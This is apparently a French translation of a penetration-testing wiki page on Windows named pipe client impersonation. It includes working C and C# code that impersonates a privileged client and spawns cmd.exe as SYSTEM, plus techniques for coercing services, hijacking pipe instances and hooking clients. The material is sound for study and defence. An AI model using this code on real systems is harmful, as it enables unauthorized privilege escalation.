# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Usurpation d’identité d’un client de canal nommé

{{#include ../../banners/hacktricks-training.md}}

L’usurpation d’identité d’un client de canal nommé est un mécanisme d’élévation locale des privilèges qui permet à un thread serveur de canal nommé d’adopter le contexte de sécurité d’un client qui s’y connecte. En pratique, un attaquant capable d’exécuter du code avec SeImpersonatePrivilege peut contraindre un client privilégié (par exemple, un service SYSTEM) à se connecter à un canal contrôlé par l’attaquant, à appeler ImpersonateNamedPipeClient, à dupliquer le jeton obtenu en jeton principal et à lancer un processus au nom du client (souvent NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Cette page porte sur la technique de base. Pour les chaînes d’exploitation de bout en bout qui contraignent SYSTEM à se connecter à votre canal, consultez les pages de la famille Potato référencées ci-dessous.

## <span class="translation-source-anchor" id="tldr"></span>En bref
- Créer un canal nommé : \\.\pipe\<random> et attendre une connexion.
- Faire en sorte qu’un composant privilégié s’y connecte (spouleur/DCOM/EFSRPC/etc.).
- Lire au moins un message depuis le canal, puis appeler ImpersonateNamedPipeClient.
- Ouvrir le jeton d’usurpation du thread actuel, appeler DuplicateTokenEx(TokenPrimary), puis CreateProcessWithTokenW/CreateProcessAsUser pour obtenir un processus SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Prérequis et API clés
- Privilèges généralement requis pour le processus/thread appelant :
  - SeImpersonatePrivilege pour usurper avec succès l’identité d’un client qui se connecte et utiliser CreateProcessWithTokenW.
  - Autre possibilité : après avoir usurpé l’identité de SYSTEM, utiliser CreateProcessAsUser, qui peut nécessiter SeAssignPrimaryTokenPrivilege et SeIncreaseQuotaPrivilege (ces privilèges sont accordés lorsque vous usurpez l’identité de SYSTEM).
- Principales API utilisées :<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (il faut lire au moins un message avant l’usurpation)
  - ImpersonateNamedPipeClient et RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW ou CreateProcessAsUser
- Niveau d’usurpation : pour effectuer des actions locales utiles, le client doit autoriser SecurityImpersonation (valeur par défaut pour de nombreux clients RPC/canal nommé locaux). Les clients peuvent réduire ce niveau avec SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION lors de l’ouverture du canal.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Flux de travail Win32 minimal (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Si ImpersonateNamedPipeClient renvoie ERROR_CANNOT_IMPERSONATE (1368), vérifiez que vous avez d’abord lu des données depuis le canal et que le client n’a pas limité l’usurpation au niveau Identification.
- Préférez DuplicateTokenEx avec SecurityImpersonation et TokenPrimary pour créer un jeton principal adapté à la création d’un processus.

## <span class="translation-source-anchor" id="net-quick-example"></span>Exemple rapide en .NET
En .NET, NamedPipeServerStream peut usurper une identité avec RunAsClient. Une fois l’usurpation effectuée, dupliquez le jeton du thread et créez un processus.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Déclencheurs/coercitions courants pour amener SYSTEM à se connecter à votre canal
Ces techniques forcent des services privilégiés à se connecter à votre canal nommé afin que vous puissiez usurper leur identité :
- Déclenchement RPC du spouleur d’impression (PrintSpoofer)
- Variantes d’activation DCOM/réflexion NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Canaux EFSRPC (EfsPotato/SharpEfsPotato)

Consultez ici les détails d’utilisation et de compatibilité :

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Si vous avez simplement besoin d’un exemple complet de création du canal et d’usurpation d’identité pour lancer un processus SYSTEM à partir d’un déclencheur de service, consultez :

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Abus de l’IPC par canal nommé et attaque MITM (ACL, courses à la première instance, interception du client)

Lorsqu’un service privilégié et un processus à faibles privilèges communiquent via `\\.\pipe\...`, traitez le canal comme toute autre frontière IPC non fiable. Au-delà de l’usurpation classique côté serveur, des ACL de canal faibles, des indicateurs de création non sécurisés et des décisions de confiance côté client peuvent tous devenir des vecteurs d’élévation de privilèges locale.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Commencez par énumérer les canaux candidats
- Listez rapidement les canaux depuis PowerShell : `Get-ChildItem \\.\pipe\`
- `pipelist64.exe` de Sysinternals est utile pour repérer le nombre d’instances et les canaux à instance unique.
- Donnez la priorité aux noms utilisés par des services exécutés en tant que `SYSTEM`, en particulier les utilitaires, les programmes de mise à jour, les lanceurs et les intermédiaires d’interface utilisateur.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>Attaque MITM via des DACL permissives et des instances supplémentaires du canal
- Tout processus capable de communiquer avec un serveur privilégié peut déjà tester son protocole et rechercher des verbes privilégiés.<sup>[[7]](#references)</sup>
- Le cas le plus intéressant est celui où la DACL accorde `FILE_GENERIC_WRITE`/`GENERIC_WRITE` sur l’objet canal. Pour les canaux nommés, cela inclut implicitement `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` partage le même bit), ce qui permet à un attaquant de créer une autre instance serveur sous le même nom.
- Comme les instances sont mises en correspondance selon l’ordre FIFO, les instances créées par un attaquant et les instances légitimes peuvent être entrelacées : créez une instance pirate avec `CreateNamedPipe`, puis ouvrez le même nom de canal avec `CreateFile` et attendez qu’un véritable client se connecte à l’instance serveur pirate.
- Résultat : observer, modifier, relayer ou désynchroniser les communications IPC privilégiées sans avoir besoin de prendre le contrôle du processus serveur d’origine.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Course à la première instance sur les descripteurs de sécurité du canal
- `lpSecurityAttributes` ne définit la DACL que lors de la création de la première instance d’un nom de canal.<sup>[[4]](#references)[[7]](#references)</sup>
- Si un service privilégié démarre tardivement et n’utilise pas `FILE_FLAG_FIRST_PIPE_INSTANCE`, un attaquant peut précréer le nom du canal avec une DACL permissive, puis laisser le service créer des instances ultérieures dans le contexte de sécurité choisi par l’attaquant.
- Cela transforme le démarrage du service en condition de concurrence : prendre la première instance, puis se connecter aux clients suivants ou les intercepter en MITM grâce à la liste de contrôle d’accès affaiblie.
- Mesure d’atténuation pour les défenseurs et point clé à vérifier pour les attaquants : vérifiez si `CreateNamedPipe(..., dwOpenMode, ...)` inclut `FILE_FLAG_FIRST_PIPE_INSTANCE`. Sinon, testez la création préalable avant le démarrage du service.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>Les vérifications de PID et de signature renforcent la sécurité, mais ne constituent pas une frontière de sécurité
- Certains produits tentent de restreindre l’accès en vérifiant `GetNamedPipeClientProcessId`, le chemin de l’image du processus ou le signataire Authenticode du client qui se connecte.<sup>[[7]](#references)</sup>
- Cela n’est utile que jusqu’à ce que vous injectiez du code dans le client légitime : une fois dans le processus de confiance, vous héritez exactement du contexte PID/image/signature attendu par le serveur.
- Pour les applications de bureau à processus séparés, il est souvent plus facile d’instrumenter le processus d’interface ou d’assistance à faibles privilèges que d’attaquer directement le service `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Intercepter le client en fonction de son modèle d’E/S
- E/S synchrones : interceptez `NtWriteFile` avant que l’appel système ne consomme le tampon, puis examinez/modifiez `NtReadFile` après son retour.<sup>[[7]](#references)</sup>
- E/S chevauchées : stockez les valeurs `OVERLAPPED`/`IoStatusBlock` observées dans `NtReadFile`, puis examinez le tampon après le retour de `GetOverlappedResult` ou la fin de l’attente correspondante.
- Ports d’achèvement : `GetQueuedCompletionStatus` mène à `NtRemoveIoCompletion` ; le `ApcContext` renvoyé renvoie à la structure `OVERLAPPED` utilisée par la lecture d’origine, ce qui constitue le bon point de pivot pour trouver le tampon désormais rempli.
- Routines d’achèvement (`ReadFileEx`) : le rappel d’achèvement est transmis sous forme d’APC. Pour falsifier les données renvoyées ou injecter des réponses synthétiques, interceptez la véritable routine d’achèvement et, pour une injection personnalisée, utilisez un répartiteur `QueueUserAPC` à un argument qui reconstitue les 3 arguments attendus par la routine.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Notes sur les outils
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) relaie le trafic des canaux nommés via une DLL d’assistance injectée et propose un flux de travail semblable à celui de Burp pour modifier et rejouer les échanges.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) adopte une approche basée sur Frida et se concentre sur l’interception de `NtReadFile`/`NtWriteFile` ainsi que sur les points de pivot asynchrones/d’achèvement ci-dessus, puis transmet le trafic à un flux de travail de modification reposant sur WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Considérations opérationnelles
- Les canaux nommés ont une faible latence ; de longues pauses pendant la modification des tampons peuvent provoquer un interblocage des services fragiles.<sup>[[7]](#references)</sup>
- Les clients pilotés par des E/S chevauchées, des ports d’achèvement ou des APC nécessitent des interceptions différentes des simples détours de `ReadFile`/`WriteFile`.
- L’injection dans le client de confiance est facilement détectable et convient généralement mieux au développement d’exploits, à l’analyse de protocoles ou au fuzzing en laboratoire local.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Dépannage et pièges à éviter
- Vous devez lire au moins un message du canal avant d’appeler ImpersonateNamedPipeClient ; sinon, vous obtiendrez ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Si le client se connecte avec SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, le serveur ne peut pas usurper complètement son identité ; vérifiez le niveau d’usurpation du jeton avec GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW nécessite SeImpersonatePrivilege pour l’appelant. En cas d’échec avec ERROR_PRIVILEGE_NOT_HELD (1314), utilisez CreateProcessAsUser après avoir déjà usurpé l’identité de SYSTEM.
- Si vous renforcez la sécurité de votre canal, assurez-vous que son descripteur de sécurité autorise la connexion du service cible ; par défaut, les canaux sous \\.\pipe sont accessibles conformément à la DACL du serveur.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Documentation Windows : ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team : élévation de privilèges via les canaux nommés Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft : sécurité et droits d’accès des canaux nommés](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft : fonction CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft : serveur de canal nommé utilisant des routines de complétion](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – un outil proxy pour les canaux nommés Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv : intercepter les canaux nommés Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv : thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
